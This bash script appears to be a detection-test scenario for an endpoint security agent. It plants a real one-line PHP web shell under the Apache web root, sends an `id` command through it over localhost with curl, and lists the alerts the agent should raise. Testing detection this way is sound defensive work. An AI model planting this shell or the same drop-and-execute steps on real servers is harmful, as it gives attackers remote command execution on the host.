#!/usr/bin/env bash
# A real PHP web shell served by Apache + PHP-FPM (T1505.003, issue #478 level 2): the
# end-to-end case web-webshell.sh only imitates with a renamed shell.
#
# The script drops a one-line PHP file under the web root, then requests it with a
# command. PHP-FPM runs it and `system()` spawns a real shell, so the shell's parent is
# a real `php-fpm*` worker, and the request it came from is in Apache's access log. The
# agent should see, in this order: the file written under the web root (YARA, if the
# content rules are loaded), the request (a webshell-like signature), the shell spawned
# by php-fpm (lineage), and pair the last two (T1505.003).
#
# The web shell is created and removed by this script, on the machine it runs on: use a
# lab VM, never a server that serves anything.
#
# Prerequisites:
#   - Apache listening on 127.0.0.1:80 with PHP-FPM wired in (Debian/Ubuntu:
#     apache2, php-fpm, `a2enmod proxy_fcgi setenvif`, `a2enconf php*-fpm`), curl,
#     access log in the default combined format (/var/log/apache2/access.log).
#   - agent.toml declares it:
#         [[logs.sources]]
#         path = "/var/log/apache2/access.log"
#         kind = "access_combined"
#   - The agent can read the log: root, or CAP_DAC_READ_SEARCH.
#
# Usage:
#   1) terminal A: sudo target/release/agent --config /etc/synthaea/agent.toml run \
#        --alerts /tmp/a --events /tmp/e
#   2) terminal B: sudo ./scenarios/web-webshell-php.sh
#   3) expected in /tmp/a within a few seconds: T1505.003 naming the WebshellLike
#      request (GET /uploads/c99.php param=cmd) and T1059 with parent php-fpm*

# Known extra alerts, measured on Rocky 9.7 (kernel 5.14): besides the expected detections the
# rig reports T1059/T1071 (and T1071/T1041 where the requests come in a burst). Each `curl` the
# script starts is a spawned process that connects, which is what the correlator's spawn + network
# rule reports. The verdict is UNEXPECTED, which does not fail a run. The sidecar is left as it
# is: changing it needs a retrain (docs/sidecar-format.md, Hash binding).
# The dropped c99.php is also matched by the YARA rule webshell_php_superglobal_exec, with a
# RESPONSE-QUARANTINE in observe mode: expected, the file is a real PHP web shell.

set -euo pipefail

. "$(dirname "${BASH_SOURCE[0]}")/../../lib/common.sh"

BASE=${1:-http://127.0.0.1}
ROOT=${WEB_ROOT:-/var/www/html}
SHELL_FILE="$ROOT/uploads/c99.php"

require_command curl
require_root "it writes under $ROOT"
require_web_server "$BASE"

cleanup() { rm -f "$SHELL_FILE"; rmdir "$ROOT/uploads" 2>/dev/null || true; }
add_cleanup cleanup

mkdir -p "$ROOT/uploads"
# shellcheck disable=SC2016  # $_GET is PHP, written to the file literally
printf '<?php system($_GET["cmd"]); ?>\n' > "$SHELL_FILE"
chmod 644 "$SHELL_FILE"
say "Dropped $SHELL_FILE"

# Let the write be scanned and the log poller start from a quiet point.
sleep 3
say "Running a command through it ..."
OUT=$(curl -s "$BASE/uploads/c99.php?cmd=id")
say "web shell answered: ${OUT:-<nothing: PHP-FPM is not serving .php>}"
[ -n "$OUT" ] || { echo "PHP is not executed by this server; the scenario proves nothing" >&2; exit 1; }
sleep 3
done_msg "T1505.003 and T1059 (parent php-fpm*)"
